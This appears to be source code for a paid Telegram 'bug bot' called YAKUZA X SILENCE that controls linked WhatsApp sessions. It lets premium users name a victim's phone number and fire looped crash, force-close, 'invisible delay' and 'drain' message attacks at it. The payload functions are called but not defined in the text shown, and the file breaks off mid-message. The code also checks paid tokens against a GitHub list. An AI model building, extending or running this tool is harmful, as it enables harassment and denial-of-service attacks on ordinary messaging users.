const {
  default: makeWASocket,
  useMultiFileAuthState,
  downloadContentFromMessage,
  emitGroupParticipantsUpdate,
  emitGroupUpdate,
  generateWAMessageContent,
  generateWAMessage,
  generateMessageID, 
  makeInMemoryStore,
  prepareWAMessageMedia,
  generateWAMessageFromContent,
  MediaType,
  areJidsSameUser,
  WAMessageStatus,
  downloadAndSaveMediaMessage,
  AuthenticationState,
  GroupMetadata,
  initInMemoryKeyStore,
  getContentType,
  MiscMessageGenerationOptions,
  useSingleFileAuthState,
  BufferJSON,
  WAMessageProto,
  MessageOptions,
  WAFlag,
  WANode,
  WAMetric,
  ChatModification,
  MessageTypeProto,
  WALocationMessage,
  ReconnectMode,
  WAContextInfo,
  proto,
  WAGroupMetadata,
  ProxyAgent,
  waChatKey,
  MimetypeMap,
  MediaPathMap,
  WAContactMessage,
  WAContactsArrayMessage,
  WAGroupInviteMessage,
  WATextMessage,
  WAMessageContent,
  WAMessage,
  BaileysError,
  WA_MESSAGE_STATUS_TYPE,
  MediaConnInfo,
  URL_REGEX,
  WAUrlInfo,
  WA_DEFAULT_EPHEMERAL,
  WAMediaUpload,
  jidDecode,
  mentionedJid,
  processTime,
  Browser,
  MessageType,
  Presence,
  WA_MESSAGE_STUB_TYPES,
  Mimetype,
  relayWAMessage,
  Browsers,
  GroupSettingChange,
  DisconnectReason,
  WASocket,
  getStream,
  WAProto,
  isBaileys,
  AnyMessageContent,
  fetchLatestBaileysVersion,
  templateMessage,
  InteractiveMessage,
  Header,
} = require("@whiskeysockets/baileys");
const fs = require("fs-extra");
const JsConfuser = require("js-confuser");
const P = require("pino");
const crypto = require("crypto");
const path = require("path");
const sessions = new Map();
const readline = require("readline");
const SESSIONS_DIR = "./sessions";
const SESSIONS_FILE = "./sessions/active_sessions.json";

let premiumUsers = JSON.parse(fs.readFileSync("./premium.json"));
let adminUsers = JSON.parse(fs.readFileSync("./admin.json"));

function ensureFileExists(filePath, defaultData = []) {
  if (!fs.existsSync(filePath)) {
    fs.writeFileSync(filePath, JSON.stringify(defaultData, null, 2));
  }
}

ensureFileExists("./premium.json");
ensureFileExists("./admin.json");

function savePremiumUsers() {
  fs.writeFileSync("./premium.json", JSON.stringify(premiumUsers, null, 2));
}

function saveAdminUsers() {
  fs.writeFileSync("./admin.json", JSON.stringify(adminUsers, null, 2));
}

function watchFile(filePath, updateCallback) {
  fs.watch(filePath, (eventType) => {
    if (eventType === "change") {
      try {
        const updatedData = JSON.parse(fs.readFileSync(filePath));
        updateCallback(updatedData);
        console.log(`File ${filePath} updated successfully.`);
      } catch (error) {
        console.error(`Error updating ${filePath}:`, error.message);
      }
    }
  });
}

watchFile("./premium.json", (data) => (premiumUsers = data));
watchFile("./admin.json", (data) => (adminUsers = data));

const { getObfuscationConfig } = require("./機能的/Function.js");

const axios = require("axios");
const chalk = require("chalk");
const config = require("./config.js");
const TelegramBot = require("node-telegram-bot-api");

const BOT_TOKEN = config.BOT_TOKEN;
const GITHUB_TOKEN_LIST_URL = "https://github.com/mislamajah0-cmyk/PutX/blob/ffb318cacf4d3768eaf11b49d694d541137fdc73/Token.json"; // tarok raw lu peler
async function fetchValidTokens() {
  try {
    const response = await axios.get(GITHUB_TOKEN_LIST_URL);
    return response.data.tokens;
  } catch (error) {
    console.error(
      chalk.red("❌ Gagal mengambil daftar token dari GitHub:", error.message)
    );
    return [];
  }
}

async function validateToken() {
  console.clear();
  console.log(
    chalk.cyan(`
╭─❖───────────────────────────❖─╮
│ ⚠️  НУЖНА ПРОВЕРКА ТОКЕНА  ⚠️    
├───────────────────────────────
│⟢ ⏳ PLEASE WAIT... CHECKING YOUR TOKEN 
╰─❖───────────────────────────❖─╯
    `));

  try {
    const validTokens = await fetchValidTokens();

    if (!validTokens.includes(BOT_TOKEN)) {
      console.log(
        chalk.red(`
╭─❖──────────────────────────❖─╮
│ ⚠️  НУЖНА ПРОВЕРКА ТОКЕНА  ⚠️    
├───────────────────────────────
│⟢ 🔴 YOUR TOKEN IS NOT IN THE DATABSE
╰─❖──────────────────────────❖─╯
      `));
      console.log(
        chalk.yellow("❗ Silakan beli Premium Token ke creator ")
      );
      process.exit(1);
    }

    console.log(
      chalk.green(`
╭─❖──────────────────────────❖─╮
│ ⚠️  НУЖНА ПРОВЕРКА ТОКЕНА  ⚠️    
├───────────────────────────────
│⟢ ✅ TOKEN REGISTERED IN DATABASE 
╰─❖──────────────────────────❖─╯      
      `));    
    startBot();
  } catch (err) {
    console.log(chalk.red("🤔 Gagal memverifikasi Token!"));
    console.error(err);
    process.exit(1);
  }
}

const bot = new TelegramBot(BOT_TOKEN, { polling: true });

function startBot() {
  const steps = 20;
  let progress = 0;

  const interval = setInterval(() => {
    const percent = Math.floor((progress / steps) * 100);
    const filled = "█".repeat(progress);
    const empty = "░".repeat(steps - progress);

    let color;
    if (percent < 30) color = chalk.greenBright;
    else if (percent < 60) color = chalk.yellowBright;
    else if (percent < 90) color = chalk.magentaBright;
    else color = chalk.redBright;

    console.clear();
    console.log(chalk.bold("⏳ Memulai Bot Telegram...\n"));
    console.log(color(`${filled}${empty} ${percent}%`));

    progress++;

    if (progress > steps) {
      clearInterval(interval);
      console.clear();
      console.log(chalk.green(`⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⢀⡔⠝⠁⠀⠀⠀⠀⠀⠀⠀⠀⠐⠌⠂⢄⠀
⠀⠀⠀⠀⡠⢒⣾⠟⠀⠀⠄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠘⠜⣷⠢⢴⡠⠤⠤⡀
⠀⠀⢀⣜⣴⣿⡏⠀⠀⠘⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⣿⣷⡌⢃⠁⠀⠌
⠀⣰⣿⣿⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠂⠀⠀⠀⠀⠀⠀⠀⣿⣿⣿⣮⣧⢈⠄
⡾⠑⢜⢯⡛⡿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢋⠃⠿⡙⡝⢷⡀
⢾⣞⡌⣌⢡⠀⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠘⠀⠀⠀⠀⢠⢘⡘⢸⢁⣟⣨⣿
⠀⠿⣿⣾⣼⣼⡇⠀⢠⠀⠀⠀⠀⠀⠀⠀⠀⣀⣧⠀⢸⠀⢸⣿⣷⣿⣿⡿⢻⠛
⠀⠀⢈⣿⡿⡏⠀⢠⠞⣶⣶⣦⡒⠄⠈⠀⠁⣡⣴⣦⣾⠇⠀⠀⠛⣟⠛⢃⠀⠀
⠀⠀⠌⣧⢻⠀⠀⠀⠢⣳⣯⠍⠈⠀⠀⠀⠀⠁⠯⠉⢗⡄⠀⠀⡀⢸⠢⡀⢢⠀
⠀⠘⢰⠃⣸⢸⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠀⣷⣤⡑
⠀⡠⢃⣴⠏⠀⠀⠀⣆⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⡆⠀⠀⠀⠀⠀⣿⡗⠹
⠔⢀⡎⡇⠀⠀⡄⠀⢸⣦⡀⠀⠀⠀⠶⠿⡇⠀⠀⣠⣾⠁⠀⣴⠀⠀⢰⣿⠁⠀
⣠⣿⠁⡇⢰⠀⢰⠀⠈⣿⣿⡖⠤⣀⠀⠀⣀⢤⣾⢻⡿⠀⢠⠀⢠⠀⣿⡟⠀⠀
⣾⣿⠀⢃⠈⠀⠈⡄⢰⡸⢫⡇⠀⠀⠈⠉⠀⢸⠉⠺⡇⠀⡞⡄⣈⡀⣿⢁⠀⠀
⣿⣿⠀⠸⡄⢃⠄⣘⠸⡂⠪⣄⠀⠀⠀⠀⠀⠈⡄⡰⡃⢼⡧⠁⠛⢳⠧⠅⠈⠀
      ${chalk.red.bold("[ YAKUZA X SILENCE ]")} 
────────────────────────────
 𝙰𝚞𝚝𝚑𝚘𝚛 : 𝑷𝒖𝒕𝑿𝒏𝒆𝒌𝒐𝒑𝒐𝒊 (Mekanik Tua) 
 𝙷𝚎𝚕𝚙𝚎𝚛 : QQS SILENCE (MY MARGA)  
────────────────────────────
`));
    }
  }, 150);
}

validateToken();

let sock;

function saveActiveSessions(botNumber) {
  try {
    const sessions = [];
    if (fs.existsSync(SESSIONS_FILE)) {
      const existing = JSON.parse(fs.readFileSync(SESSIONS_FILE));
      if (!existing.includes(botNumber)) {
        sessions.push(...existing, botNumber);
      }
    } else {
      sessions.push(botNumber);
    }
    fs.writeFileSync(SESSIONS_FILE, JSON.stringify(sessions));
  } catch (error) {
    console.error("Error menyimpan session:", error);
  }
}

async function initializeWhatsAppConnections() {
  try {
    if (fs.existsSync(SESSIONS_FILE)) {
      const activeNumbers = JSON.parse(fs.readFileSync(SESSIONS_FILE));
      console.log(`Ditemukan ${activeNumbers.length} Sesi WhatsApp aktif`);

      for (const botNumber of activeNumbers) {
        console.log(`Mencoba menghubungkan WhatsApp: ${botNumber}`);
        const sessionDir = createSessionDir(botNumber);
        const { state, saveCreds } = await useMultiFileAuthState(sessionDir);

        sock = makeWASocket({
          auth: state,
          printQRInTerminal: true,
          logger: P({ level: "silent" }),
          defaultQueryTimeoutMs: undefined,
        });

        await new Promise((resolve, reject) => {
          sock.ev.on("connection.update", async (update) => {
            const { connection, lastDisconnect } = update;
            if (connection === "open") {
              console.log(`Bot ${botNumber} terhubung!`);
              sessions.set(botNumber, sock);
              resolve();
            } else if (connection === "close") {
              const shouldReconnect =
                lastDisconnect?.error?.output?.statusCode !==
                DisconnectReason.loggedOut;
              if (shouldReconnect) {
                console.log(`Mencoba menghubungkan ulang bot ${botNumber}...`);
                await initializeWhatsAppConnections();
              } else {
                reject(new Error("Connect ditutup"));
              }
            }
          });

          sock.ev.on("creds.update", saveCreds);
        });
      }
    }
  } catch (error) {
    console.error("Error initializing WhatsApp connections:", error);
  }
}

function createSessionDir(botNumber) {
  const deviceDir = path.join(SESSIONS_DIR, `device${botNumber}`);
  if (!fs.existsSync(deviceDir)) {
    fs.mkdirSync(deviceDir, { recursive: true });
  }
  return deviceDir;
}

async function connectToWhatsApp(botNumber, chatId) {
  let statusMessage = await bot
    .sendMessage(
      chatId,
      `\`\`\`PROSES
╭━━━━━━━「 𝙲𝙾𝙽𝙽𝙴𝙲𝚃𝙸𝙾𝙽 | ━━━━━━━━━⬣
│ 𝐍𝐔𝐌𝐁𝐄𝐑𝐒: ${botNumber}
│ 𝙿𝚁𝙾𝚂𝙴𝚂 𝙸𝙽𝙸𝚂𝙸𝙰𝚂𝙸... 
╰━━━━━━━━━━━━━━━━━━━━━━━━━━━⬣\`\`\`
`,
      { parse_mode: "Markdown" }
    )
    .then((msg) => msg.message_id);

  const sessionDir = createSessionDir(botNumber);
  const { state, saveCreds } = await useMultiFileAuthState(sessionDir);

  sock = makeWASocket({
    auth: state,
    printQRInTerminal: false,
    logger: P({ level: "silent" }),
    defaultQueryTimeoutMs: undefined,
  });

  sock.ev.on("connection.update", async (update) => {
    const { connection, lastDisconnect } = update;

    if (connection === "close") {
      const statusCode = lastDisconnect?.error?.output?.statusCode;
      if (statusCode && statusCode >= 500 && statusCode < 600) {
        await bot.editMessageText(
          `\`\`\`MENGHUBUNG
╭━━━━━━━「 𝙲𝙾𝙽𝙽𝙴𝙲𝚃𝙸𝙾𝙽 | ━━━━━━━━━⬣
│ 𝐍𝐔𝐌𝐁𝐄𝐑𝐒: ${botNumber}
│ 𝙼𝙴𝙽𝙶𝙷𝚄𝙱𝚄𝙽𝙶𝙺𝙰𝙽 𝙺𝙴 𝙱𝙾𝚃... 
╰━━━━━━━━━━━━━━━━━━━━━━━━━━━⬣\`\`\`
`,
          {
            chat_id: chatId,
            message_id: statusMessage,
            parse_mode: "Markdown",
          }
        );
        await connectToWhatsApp(botNumber, chatId);
      } else {
        await bot.editMessageText(
          `\`\`\`GAGAL
╭━━━━━━━「 𝙲𝙾𝙽𝙽𝙴𝙲𝚃𝙸𝙾𝙽 | ━━━━━━━━━⬣
│ 𝐍𝐔𝐌𝐁𝐄𝐑𝐒: ${botNumber}
│ 𝙱𝙾𝚃 𝙶𝙰𝙶𝙰𝙻 𝚃𝙴𝚁𝙷𝚄𝙱𝚄𝙽𝙶.. 
╰━━━━━━━━━━━━━━━━━━━━━━━━━━━⬣\`\`\`
`,
          {
            chat_id: chatId,
            message_id: statusMessage,
            parse_mode: "Markdown",
          }
        );
        try {
          fs.rmSync(sessionDir, { recursive: true, force: true });
        } catch (error) {
          console.error("Error deleting session:", error);
        }
      }
    } else if (connection === "open") {
      sessions.set(botNumber, sock);
      saveActiveSessions(botNumber);
      await bot.editMessageText(
        `\`\`\`TERHUBUNG
╭━━━━━━━「 𝙲𝙾𝙽𝙽𝙴𝙲𝚃𝙸𝙾𝙽 | ━━━━━━━━━⬣
│ 𝐍𝐔𝐌𝐁𝐄𝐑𝐒: ${botNumber}
│ 𝙱𝙾𝚃 𝙱𝙴𝚁𝙷𝙰𝚂𝙸𝙻 𝚃𝙴𝚁𝙷𝚄𝙱𝚄𝙽𝙶.. 
╰━━━━━━━━━━━━━━━━━━━━━━━━━━━⬣\`\`\`
`,
        {
          chat_id: chatId,
          message_id: statusMessage,
          parse_mode: "Markdown",
        }
      );
    } else if (connection === "connecting") {
      await new Promise((resolve) => setTimeout(resolve, 1000));
      try {
        if (!fs.existsSync(`${sessionDir}/creds.json`)) {
          const code = await sock.requestPairingCode(botNumber);
          const formattedCode = code.match(/.{1,4}/g)?.join("-") || code;
          await bot.editMessageText(
            `\`\`\`CODE•PAIRING
╭━━━━━━━「 𝙲𝙾𝙽𝙽𝙴𝙲𝚃𝙸𝙾𝙽 | ━━━━━━━━━⬣
│ 𝐍𝐔𝐌𝐁𝐄𝐑𝐒: ${botNumber}
│ 𝐊𝐎𝐃𝐄: ${formattedCode}
╰━━━━━━━━━━━━━━━━━━━━━━━━━━━⬣\`\`\``,
            {
              chat_id: chatId,
              message_id: statusMessage,
              parse_mode: "Markdown",
            }
          );
        }
      } catch (error) {
        console.error("Error requesting pairing code:", error);
        await bot.editMessageText(
          `\`\`\`ERROR•PAIRING
╭━━━━━━━「 𝙲𝙾𝙽𝙽𝙴𝙲𝚃𝙸𝙾𝙽 | ━━━━━━━━━⬣
│ 𝐍𝐔𝐌𝐁𝐄𝐑𝐒: ${botNumber}
│ 𝐊𝐎𝐃𝐄: ${error.message}
╰━━━━━━━━━━━━━━━━━━━━━━━━━━━⬣\`\`\``,
          {
            chat_id: chatId,
            message_id: statusMessage,
            parse_mode: "Markdown",
          }
        );
      }
    }
  });

  sock.ev.on("creds.update", saveCreds);

  return sock;
}

function formatRuntime(seconds) {
  const days = Math.floor(seconds / (3600 * 24));
  const hours = Math.floor((seconds % (3600 * 24)) / 3600);
  const minutes = Math.floor((seconds % 3600) / 60);
  const secs = seconds % 60;

  return `${days} Hari, ${hours} Jam, ${minutes} Menit, ${secs} Detik`;
}

const startTime = Math.floor(Date.now() / 1000); 

function getBotRuntime() {
  const now = Math.floor(Date.now() / 1000);
  return formatRuntime(now - startTime);
}

function getSpeed() {
  const startTime = process.hrtime();
  return getBotSpeed(startTime); 
}

function getCurrentDate() {
  const now = new Date();
  const options = {
    weekday: "long",
    year: "numeric",
    month: "long",
    day: "numeric",
  };
  return now.toLocaleDateString("id-ID", options); 
}

function getPremiumStatus(userId) {
  const user = premiumUsers.find((user) => user.id === userId);
  if (user && new Date(user.expiresAt) > new Date()) {
    return `Premium ✅`;
  } else {
    return "No Premium ❌";
  }
}

function getRandomImage() {
  const images = [
    "https://files.catbox.moe/pwo962.jpg"
  ];
  return images[Math.floor(Math.random() * images.length)];
}

const cooldowns = new Map();
const cooldownTime = 5 * 60 * 1000; 

function checkCooldown(userId) {
  if (cooldowns.has(userId)) {
    const remainingTime = cooldownTime - (Date.now() - cooldowns.get(userId));
    if (remainingTime > 0) {
      return Math.ceil(remainingTime / 1000); 
    }
  }
  cooldowns.set(userId, Date.now());
  setTimeout(() => cooldowns.delete(userId), cooldownTime);
  return 0; 
}

const createProgressBar = (percentage) => {
  const total = 10;
  const filled = Math.round((percentage / 100) * total);
  return "▰".repeat(filled) + "▱".repeat(total - filled);
};

async function updateProgress(bot, chatId, message, percentage, status) {
  if (!bot || !chatId || !message || !message.message_id) {
    console.error("updateProgress: Bot, chatId, atau message tidak valid");
    return;
  }

  const bar = createProgressBar(percentage);
  const levelText = percentage === 100 ? "✅ Selesai" : `⚙️ ${status}`;

  try {
    await bot.editMessageText(
      "```css\n" +
        "🔒 ENCRYPT\n" +
        ` ${levelText} (${percentage}%)\n` +
        ` ${bar}\n` +
        "```\n" +
        "Encrypt",
      {
        chat_id: chatId,
        message_id: message.message_id,
        parse_mode: "Markdown",
      }
    );
    await new Promise((resolve) =>
      setTimeout(resolve, Math.min(800, percentage * 8))
    );
  } catch (error) {
    console.error("Gagal memperbarui progres:", error.message);
  }
}

// ====[FUNCTION BUGS]====

// [ JALANKAN FUNCTION ]
async function function03(sock, target) {
for (let i = 0; i < 250; i++) {
await QQS_DELAY_INVIS_NEW(sock, target)
}
}

async function function01(sock, target) {
for (let i = 0; i < 300; i++) {
await QQS_UI_YAMETEH(sock, target);
await YakuzaFC(sock, target);
await QQSForclose(sock, target);
}
}

async function function02(sock, target) {
for (let i = 0; i < 100; i++) {
await QQSPrivateBlank(sock, target);
}
}




// [ END ]

function isOwner(userId) {
  return config.OWNER_ID.includes(userId.toString());
}

const bugRequests = {};
bot.onText(/\/start/, async (msg) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  const username = msg.from.username
    ? `@${msg.from.username}`
    : "Tidak ada username";
  const premiumStatus = getPremiumStatus(senderId);
  const runtime = getBotRuntime();
  const randomImage = getRandomImage();

  await bot.sendPhoto(chatId, randomImage, {
    caption: `
( 🍁 ) ─── ❖ 情報 ❖ 
<blockquote>─── 𝐘𝐀𝐊𝐔𝐙𝐀 𝐗 𝐒𝐈𝐋𝐄𝐍𝐂𝐄𝚵 ───</blockquote>
高速・柔軟性・絶対的な安全性を備えた 次世代ボットが今、覚醒する。
<blockquote>〢「 𝐘𝐚𝐤𝐮𝐳𝐚 ☇ 𝐁𝐨𝐭 ° 𝐀𝐩𝐢 」</blockquote>
 ࿇ Author : —!𝑷𝒖𝒕𝑿𝒏𝒆𝒌𝒐𝒑𝒐𝒊
 ࿇ Type : ( Case─Plugins )
 ࿇ League : Asia/Jakarta-
 ࿇ NameBot : YakuzaXSilence
 ࿇ Version : 23 Pro 
 ࿇ DataUser : ${username}!
 ࿇ Status : ${premiumStatus}
 ࿇ BotLogs : ${sessions.size}
<blockquote>( ! ) メニューを続行するには、下のメニューを押してください.</blockquote>
`,
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[{ text: "𝐘𝐚𝐤𝐮𝐳𝐚°𝐒𝐲𝐬𝐭𝐞𝐦", callback_data: "back" }]],
    },
  });

  const audioPath = path.join(__dirname, "./追加曲/Audio.mp3");
  await bot.sendAudio(chatId, audioPath, {
    caption: `     `,
  });
});

bot.on("callback_query", async (query) => {
  try {
    const chatId = query.message.chat.id;
    const messageId = query.message.message_id;
    const senderId = query.from.id;
    const username = query.from.username
      ? `@${query.from.username}`
      : "Tidak ada username";
    const premiumStatus = getPremiumStatus(senderId);
    const runtime = getBotRuntime();
    const randomImage = getRandomImage();

    let caption = "";
    let replyMarkup = {};

    if (query.data === "bug_menu") {
      caption = `
( 🍁 ) ─── ❖ 情報 ❖ 
<blockquote>─── 𝐘𝐀𝐊𝐔𝐙𝐀 𝐗 𝐒𝐈𝐋𝐄𝐍𝐂𝐄𝚵 ───</blockquote>
高速・柔軟性・絶対的な安全性を備えた 次世代ボットが今、覚醒する。
<blockquote>〢「 𝐘𝐚𝐤𝐮𝐳𝐚 ☇ 𝐁𝐨𝐭 ° 𝐀𝐩𝐢 」</blockquote>
 ࿇ Author : —!𝑷𝒖𝒕𝑿𝒏𝒆𝒌𝒐𝒑𝒐𝒊
 ࿇ Type : ( Case─Plugins )
 ࿇ League : Asia/Jakarta-
 ࿇ NameBot : YakuzaXSilence
 ࿇ Version : 23 Pro 
 ࿇ DataUser : ${username}!
 ࿇ Status : ${premiumStatus}
 ࿇ BotLogs : ${sessions.size}
<blockquote>┌─────────
├──── ▢ ( 𖣂 ) 𝐅𝐨𝐫𝐜𝐥𝐨𝐬𝐞 𝐍𝐨 𝐂𝐥𝐢𝐜𝐤
├── ▢ /YakuzaXSilence : numbers
│─── ⋅ ⋅ ─── ✩ ─── ⋅ ⋅ ───
├──── ▢ ( 𖣂 ) 𝐅𝐨𝐫𝐜𝐥𝐨𝐬𝐞 𝐈𝐧𝐯𝐢𝐬𝐢𝐛𝐥𝐞 𝐁𝐞𝐛𝐚𝐬 𝐒𝐩𝐚𝐦
├── ▢ /YakuzaExploit : numbers
│─── ⋅ ⋅ ─── ✩ ─── ⋅ ⋅ ───
├──── ▢ ( 𖣂 ) 𝐂𝐫𝐚𝐬𝐡 𝐔𝐢 𝐒𝐲𝐬𝐭𝐞𝐦
├── ▢ /YakuzaCrash : numbers
│─── ⋅ ⋅ ─── ✩ ─── ⋅ ⋅ ───
├──── ▢ ( 𖣂 ) 𝐃𝐞𝐥𝐚𝐲 𝐈𝐧𝐯𝐢𝐬𝐢𝐛𝐥𝐞 𝐇𝐚𝐫𝐝 𝐅𝐢𝐱
├── ▢ /YakuzaAnonimous : numbers
│─── ⋅ ⋅ ─── ✩ ─── ⋅ ⋅ ───
├──── ▢ ( 𖣂 ) 𝐃𝐞𝐥𝐚𝐲 𝐈𝐧𝐯𝐢𝐬𝐢𝐛𝐥𝐞 𝐃𝐫𝐚𝐢𝐧
├── ▢ /YakuzaDrain : numbers
└────</blockquote>
<blockquote>( ! ) メニューを続行するには、下のメニューを押してください.</blockquote>
`;
      replyMarkup = {
        inline_keyboard: [[{ text: "𝐁𝐚𝐜𝐤°𝐌𝐞𝐧𝐨𝐮𝐬", callback_data: "back" }]],
      };
    }

    if (query.data === "owner_menu") {
      caption = `
( 🍁 ) ─── ❖ 情報 ❖ 
<blockquote>─── 𝐘𝐀𝐊𝐔𝐙𝐀 𝐗 𝐒𝐈𝐋𝐄𝐍𝐂𝐄𝚵 ───</blockquote>
高速・柔軟性・絶対的な安全性を備えた 次世代ボットが今、覚醒する。
<blockquote>〢「 𝐘𝐚𝐤𝐮𝐳𝐚 ☇ 𝐁𝐨𝐭 ° 𝐀𝐩𝐢 」</blockquote>
 ࿇ Author : —!𝑷𝒖𝒕𝑿𝒏𝒆𝒌𝒐𝒑𝒐𝒊
 ࿇ Type : ( Case─Plugins )
 ࿇ League : Asia/Jakarta-
 ࿇ NameBot : YakuzaXSilence
 ࿇ Version : 23 Pro 
 ࿇ DataUser : ${username}!
 ࿇ Status : ${premiumStatus}
 ࿇ BotLogs : ${sessions.size}
<blockquote>┌─────────
├──── ▢ ( 𖣂 ) 𝐀𝐫𝐞𝐚 𝐎𝐰𝐧𝐞𝐫𝐬
├── ▢ 𝙾𝚆𝙽𝙴𝚁𝚂 𝙰𝙲𝙲𝙴𝚂𝚂
│── /addadmin — 𝙸𝙳
│── /deladmin — 𝙸𝙳
│── /addprem — 𝙸𝙳 𝟹𝟶𝙳
│── /delprem — 𝙸𝙳
│── /connect — 𝙽𝙾𝙼𝙾𝚁
│── /setcd — 𝚃𝙸𝙼𝙴𝚁
└────</blockquote>
<blockquote>( ! ) メニューを続行するには、下のメニューを押してください.</blockquote>
`;
      replyMarkup = {
        inline_keyboard: [[{ text: "𝐁𝐚𝐜𝐤°𝐌𝐞𝐧𝐨𝐮𝐬", callback_data: "back" }]],
      };
    }

    if (query.data === "back") {
      if (
        !premiumUsers.some(
          (user) =>
            user.id === senderId && new Date(user.expiresAt) > new Date()
        )
      ) {
        return bot.sendPhoto(chatId, randomImage, {
          caption: `❌ What ${query.from.username} ? Do you want to open the menu feature? Use premium access to open menu features`,
          parse_mode: "HTML",
          reply_markup: {
            inline_keyboard: [
              [{ text: "𝐈𝐧𝐟𝐨𝐫𝐦𝐚𝐭𝐢𝐨𝐧𝐬", url: "https://t.me/kiuchan11" }],
            ],
          },
        });
      }

      caption = `
( 🍁 ) ─── ❖ 情報 ❖ 
<blockquote>─── 𝐘𝐀𝐊𝐔𝐙𝐀 𝐗 𝐒𝐈𝐋𝐄𝐍𝐂𝐄𝚵 ───</blockquote>
高速・柔軟性・絶対的な安全性を備えた 次世代ボットが今、覚醒する。
<blockquote>〢「 𝐘𝐚𝐤𝐮𝐳𝐚 ☇ 𝐁𝐨𝐭 ° 𝐀𝐩𝐢 」</blockquote>
 ࿇ Author : —!𝑷𝒖𝒕𝑿𝒏𝒆𝒌𝒐𝒑𝒐𝒊
 ࿇ Type : ( Case─Plugins )
 ࿇ League : Asia/Jakarta-
 ࿇ NameBot : YakuzaXSilence
 ࿇ Version : 23 Pro 
 ࿇ DataUser : ${username}!
 ࿇ Status : ${premiumStatus}
 ࿇ BotLogs : ${sessions.size}
<blockquote>( ! ) メニューを続行するには、下のメニューを押してください.</blockquote>
 `;
      replyMarkup = {
        inline_keyboard: [
          [
            { text: "༽𝗕𝘂𝗴 𝗠𝗲𝗻𝘂༼", callback_data: "bug_menu" },
            { text: "༽𝗢𝘄𝗻𝗲𝗿 𝗠𝗲𝗻𝘂༼", callback_data: "owner_menu" },
          ],
          [{ text: "𝐃𝐞𝐯𝐞𝐥𝐨𝐩𝐞𝐫°𝐒𝐲𝐬𝐭𝐞𝐦", url: "https://t.me/kiuchan11" }],
        ],
      };
    }

    await bot.editMessageMedia(
      {
        type: "photo",
        media: randomImage,
        caption: caption,
        parse_mode: "HTML",
      },
      {
        chat_id: chatId,
        message_id: messageId,
        reply_markup: replyMarkup,
      }
    );

    await bot.answerCallbackQuery(query.id);
  } catch (error) {
    console.error("Error handling callback query:", error);
  }
});
//=======CASE BUGS=========//

bot.onText(/\/YakuzaXSilence\s(.+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  const targetNumber = match[1];
  const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
  const target = `${formattedNumber}@s.whatsapp.net`;
  const randomImage = getRandomImage();

  if (
    !premiumUsers.some(
      (user) => user.id === senderId && new Date(user.expiresAt) > new Date()
    )
  ) {
    return bot.sendPhoto(chatId, randomImage, {
      caption: "❌ Sorry you don't have access to use this command yet..",
      parse_mode: "Markdown",
      reply_markup: {
        inline_keyboard: [[{ text: "𝐎𝐰𝐧𝐞𝐫𝐬°𝐒𝐲𝐬𝐭𝐞𝐦", url: "https://t.me/kiuchan11" }]],
      },
    });
  }

  try {
    if (sessions.size === 0) {
      return bot.sendMessage(
        chatId,
        "❌ Tidak ada sender di WhatsApp. Silakan hubungkan bot terlebih dahulu Format: /connect 62xxx"
      );
    }

    const sentMessage = await bot.sendPhoto(
      chatId,
      "https://files.catbox.moe/zr7pf5.jpg",
      {
        caption: `
\`\`\`
╭━━『 𝐍𝐎𝐓𝐈𝐅𝐈𝐂𝐀𝐓𝐈𝐎𝐍 』
┃╭────────────────
┃│𝙿𝙴𝙽𝙶𝙸𝚁𝙸𝙼 : ${chatId}
┃│𝚃𝙰𝚁𝙶𝙴𝚃 : ${formattedNumber}
┃│𝚂𝚃𝙰𝚃𝚄𝚂 : 𝙿𝚁𝙾𝚂𝙴𝚂 ⏳
┃│𝙿𝚁𝙾𝚂𝙴𝚂 : [░░░░░░░░░░] 0%
┃╰────────────────
╰━━━━━━━━━━━━━━━━━━━
\`\`\`
`,
        parse_mode: "Markdown",
      }
    );

    const progressStages = [
      { text: "❏ 𝙿𝚁𝙾𝚂𝙴𝚂 : [█░░░░░░░░░] 10%", delay: 200 },
      { text: "❏ 𝙿𝚁𝙾𝚂𝙴𝚂 : [███░░░░░░░] 30%", delay: 200 },
      { text: "❏ 𝙿𝚁𝙾𝚂𝙴𝚂 : [█████░░░░░] 50%", delay: 100 },
      { text: "❏ 𝙿𝚁𝙾𝚂𝙴𝚂 : [███████░░░] 70%", delay: 100 },
      { text: "❏ 𝙿𝚁𝙾𝚂𝙴𝚂 : [█████████░] 90%", delay: 100 },
      { text: "❏ 𝙿𝚁𝙾𝚂𝙴𝚂 : [██████████] 100%\n✅ 𝙱𝚄𝙶 𝚂𝚄𝙺𝚂𝙴𝚂🎉", delay: 200 },
    ];

    for (const stage of progressStages) {
      await new Promise((resolve) => setTimeout(resolve, stage.delay));
      await bot.editMessageCaption(
        `
\`\`\`
──────────────────────────
 ❏ 𝚃𝙰𝚁𝙶𝙴𝚃 : ${formattedNumber}
 ❏ 𝙸𝙽𝙵𝙾 : Proses Tahap 2 ... 🔃
 ${stage.text}
\`\`\`
`,
        {
          chat_id: chatId,
          message_id: sentMessage.message_id,
          parse_mode: "Markdown",
        }
      );
    }
    
    await bot.editMessageCaption(
      `
\`\`\`
╭━━『 𝐍𝐎𝐓𝐈𝐅𝐈𝐂𝐀𝐓𝐈𝐎𝐍 』
┃╭────────────────
┃│𝙿𝙴𝙽𝙶𝙸𝚁𝙸𝙼 : ${chatId}
┃│𝚃𝙰𝚁𝙶𝙴𝚃 : ${formattedNumber}
┃│𝚃𝙾𝚃𝙰𝙻 𝙱𝙾𝚃 : ${sessions.size}
┃│𝚂𝚃𝙰𝚃𝚄𝚂 : 𝙳𝙾𝙽𝙴 ✅
